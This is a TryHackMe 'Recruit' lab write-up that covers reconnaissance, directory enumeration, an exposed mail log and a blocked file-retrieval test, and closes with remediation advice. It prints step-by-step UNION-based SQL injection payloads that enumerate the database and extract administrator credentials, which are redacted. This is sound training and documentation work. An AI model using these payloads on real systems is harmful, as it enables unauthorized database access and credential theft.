# TryHackMe – Recruit | Penetration Testing Writeup

## 1. About TryHackMe

[TryHackMe](https://tryhackme.com/) is an online cybersecurity training platform that provides hands-on labs and guided learning paths. It allows learners to develop practical skills in penetration testing, network security, web application security, and vulnerability assessment through simulated environments.

## 2. Room Overview

**Room:** Recruit  
**Target IP:** `10.49.144.243`  
**Difficulty:** As assigned by TryHackMe  
**Environment:** Linux-based target machine  
**Focus Areas:** Reconnaissance, Enumeration, Web Application Security, File Access Testing, SQL Injection and Authentication Testing.

The objective was to investigate the target web application, identify exposed services and application functionality, test security weaknesses, and obtain administrative access within the authorized lab environment.

## 3. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service enumeration |
| Gobuster | Directory and file enumeration |
| Web Browser | Application testing and manual exploitation |
| Kali Linux | Penetration testing environment |
| SQL Injection Payloads | Database enumeration and vulnerability validation |

## 4. Attack Flowchart

```mermaid
flowchart TD
    A[Start] --> B[Target Reconnaissance]
    B --> C[Nmap Port Scanning]
    C --> D[Gobuster Enumeration]
    D --> E[Web Application Inspection]
    E --> F[API and Mail Log Analysis]
    F --> G[File Access Testing]
    G --> H[SQL Injection Testing]
    H --> I[Database Enumeration]
    I --> J[Administrator Authentication]
    J --> K[Admin Dashboard Access]
    K --> L[Document Findings and Remediation]
```

## 5. Reconnaissance

### 5.1 Nmap Scanning

The first step was to identify open ports and determine the services running on the target machine.

**Command:**

```bash
nmap -sV -sC -p- 10.49.144.243
```

**Options:**
- `-sV` – Detect service versions.
- `-sC` – Run default Nmap scripts.
- `-p-` – Scan all TCP ports.

**Observed Results:**

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 8.2p1 |
| 53 | DNS | ISC BIND 9.16.1 |
| 80 | HTTP | Apache 2.4.41 |

The scan identified three open services. HTTP on port 80 was selected for further web application enumeration.

**Screenshot – Nmap Results**

![Nmap scan results](Screenshot_9-12-2026_121035_tryhackme.com.jpeg)

### 5.2 Gobuster Directory Enumeration

Gobuster was used to identify publicly accessible directories and files on the web server.

**Command:**

```bash
gobuster dir -u http://10.49.144.243 \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x php,js,html,py,php.bak
```

**Important discovered paths:**

| Path | HTTP Status | Observation |
|---|---:|---|
| `/mail` | 200 | Mail directory |
| `/assets` | 200 | Application assets |
| `/file.php` | 200 | File-related endpoint |
| `/api.php` | 200 | API endpoint |
| `/logout.php` | 200 | Logout functionality |
| `/config.php` | 200 | Configuration-related endpoint |
| `/dashboard.php` | 200 | Dashboard endpoint |
| `/phpmyadmin` | 200 | phpMyAdmin path |
| `/server-status` | 403 | Access forbidden |

HTTP status 200 indicates an accessible response, not necessarily that the underlying resource exposes sensitive information.

**Screenshot – Gobuster Results**

![Gobuster enumeration results](Screenshot_9-12-2026_121458_tryhackme.com.jpeg)

## 6. Initial Enumeration

After identifying the web application, its login page and publicly accessible functionality were inspected.

### 6.1 Login Page

The application presented a recruitment portal login interface.

![Recruit login page](Screenshot_9-12-2026_121718_tryhackme.com.jpeg)

### 6.2 API Documentation

The application exposed an API documentation section. Its FAQ described an endpoint for retrieving candidate CVs:

```text
/file.php?cv=<URL>
```

This endpoint became relevant during file-access testing.

![Recruit API documentation](Screenshot_9-12-2026_121740_tryhackme.com.jpeg)

### 6.3 Mail Log Enumeration

The mail log was accessible at:

```text
http://10.49.144.243/mail/mail.log
```

The log contained an internal recruitment deployment email. It disclosed that temporary HR login credentials were stored in the application configuration file during the initial rollout.

It also indicated that administrator credentials were maintained in the backend database.

**Security observation:** Exposing internal mail logs can disclose sensitive operational information and help attackers identify potential attack paths.

![Exposed mail log](Screenshot_9-12-2026_121950_tryhackme.com.jpeg)

## 7. Steps of Attack

### 7.1 File Access / Configuration Exposure Investigation

The API documentation indicated that candidate CVs could be fetched through the `file.php` endpoint.

The following request was tested:

```text
http://10.49.144.243/file.php?cv=config.php
```

**Observed response:**

```text
Only local files are allowed
```

![File access restriction](Screenshot_9-12-2026_122215_tryhackme.com.jpeg)

This screenshot confirms that the tested request was rejected by the application's file restriction. It does not independently demonstrate a successful LFI exploit.

The supplied evidence also contains a screenshot of application configuration information, including temporary HR credentials. Those credentials are intentionally redacted from this report.

**Security observation:**
- Sensitive configuration data should never be exposed through public endpoints.
- Credentials should not be hardcoded in application files.
- File retrieval functionality must enforce strict path validation and access controls.

![Redacted configuration evidence](Screenshot_9-12-2026_122258_tryhackme.com.jpeg)

### 7.2 SQL Injection Testing

The candidate search functionality was tested for SQL injection.

An initial single-quote input was submitted:

```sql
'
```

The application returned a MySQL syntax error, suggesting that user input was being incorporated into a database query without safe handling.

![SQL error response](Screenshot_9-12-2026_122349_tryhackme.com.jpeg)

#### Step 1: Identifying the Number of Columns

A UNION-based SQL injection test was performed.

An initial one-column payload:

```sql
' UNION SELECT 1-- -
```
![One-column UNION test](Screenshot_9-12-2026_122523_tryhackme.com.jpeg)
returned a column mismatch error.
![Three -column UNION test](Screenshot_9-12-2026_12269_tryhackme.com.jpeg)

A four-column payload was then tested:

```sql
' UNION SELECT 1,2,3,4-- -
```

The application returned the candidate records along with the injected values, indicating that the query contained four columns.

![Four-column UNION test](Screenshot_9-12-2026_122622_tryhackme.com.jpeg)

#### Step 2: Identifying the Database

The database name was retrieved using:

```sql
' UNION SELECT 1,2,database(),4-- -
```

The result revealed the database name:

```text
recruit_db
```

![Database identification](Screenshot_9-12-2026_122718_tryhackme.com.jpeg)

#### Step 3: Enumerating Database Tables

The `information_schema.tables` metadata was queried to identify tables belonging to the application database.

```sql
' UNION SELECT 1,2,group_concat(table_name),4
FROM information_schema.tables
WHERE table_schema='recruit_db'-- -
```

The discovered tables included:

- `candidates`
- `users`

![Database table enumeration](Screenshot_9-12-2026_122821_tryhackme.com.jpeg)

#### Step 4: Enumerating Table Columns

The columns of the `users` table were investigated through database metadata.

```sql
' UNION SELECT 1,2,group_concat(column_name),4
FROM information_schema.columns
WHERE table_name='users'-- -
```

The returned information exposed user-related database fields, including `username` and `password`.

![Database column enumeration](Screenshot_9-12-2026_122945_tryhackme.com.jpeg)

#### Step 5: Credential Exposure

The next query extracted user-related credential data from the `users` table.

```sql
' UNION SELECT 1,2,
group_concat(username,':',password SEPARATOR '<br>'),
4 FROM users-- -
```

The application returned administrator credential information.

**Note:** Actual usernames, passwords, and other authentication secrets have been redacted from this public writeup.

![Redacted SQL credential extraction](Screenshot_9-12-2026_123115_tryhackme.com.jpeg)

### 7.3 Administrator Access

The exposed administrator credentials were used to authenticate to the recruitment portal.

![ Administrator Login ](Screenshot_9-12-2026_12373_tryhackme.com.jpeg)

Successful authentication provided access to the administrator dashboard.

The dashboard displayed administrative functionality, including:

- Candidate application records.
- Application status information.
- Approve and Reject actions.
- An administrator-only flag section.

The actual flag value is intentionally redacted.

![Redacted administrator dashboard](Screenshot_9-12-2026_123242_tryhackme.com.jpeg)

## 8. Vulnerabilities Identified

| Vulnerability | Evidence / Impact |
|---|---|
| SQL Injection | User input caused SQL errors and allowed UNION-based database enumeration. |
| Sensitive Information Exposure | Exposed mail logs disclosed internal deployment information. |
| Credential Exposure | Database query results exposed administrator authentication data. |
| Insecure File Handling | File retrieval functionality required security review; the tested request was blocked. |
| Excessive Information Disclosure | Database metadata and application details were returned through the search functionality. |

## 9. Remediation

### 9.1 Prevent SQL Injection

- Use parameterized queries and prepared statements.
- Avoid constructing SQL queries through direct string concatenation.
- Validate and sanitize user input.
- Apply least-privilege database permissions.
- Disable verbose SQL error messages in production.

### 9.2 Secure Sensitive Files

- Store credentials outside the public web directory.
- Restrict direct access to configuration files.
- Use environment variables or a secure secrets manager.
- Ensure sensitive files cannot be retrieved through user-controlled parameters.

### 9.3 Protect Mail Logs

- Restrict access to internal mail logs.
- Store logs outside the web root.
- Remove credentials and sensitive operational information from log messages.
- Apply appropriate access permissions.

### 9.4 Improve Authentication Security

- Store passwords using strong salted password hashing.
- Implement secure session management.
- Apply rate limiting to login attempts.
- Enforce role-based access control.
- Rotate credentials if exposure is suspected.

### 9.5 Secure File Retrieval Endpoints

- Use strict allowlists for permitted files.
- Canonicalize and validate file paths.
- Prevent path traversal.
- Restrict access to authorized users.
- Avoid accepting arbitrary file paths from user input.

## 10. What I Learned

Through this room, I gained practical experience in:

- Performing Nmap-based network reconnaissance.
- Enumerating web directories using Gobuster.
- Inspecting web application endpoints and API documentation.
- Investigating exposed application logs.
- Testing file retrieval restrictions.
- Identifying SQL injection through database error responses.
- Using UNION-based SQL injection for database enumeration.
- Understanding the security impact of exposed credentials.
- Analyzing administrative functionality and access controls.
- Documenting vulnerabilities and recommending remediation.

## 11. Conclusion

The Recruit room provided practical exposure to web application penetration testing, reconnaissance, enumeration, and SQL injection.

The most significant demonstrated weakness was SQL injection in the candidate search functionality. It allowed database enumeration and exposed administrator credential information, which was subsequently used to access the administrative dashboard.

The exercise reinforced the importance of secure query handling, sensitive information protection, secure authentication, and proper access control.

**Disclaimer:** This writeup is for educational purposes and documents testing performed in the authorized TryHackMe lab environment.
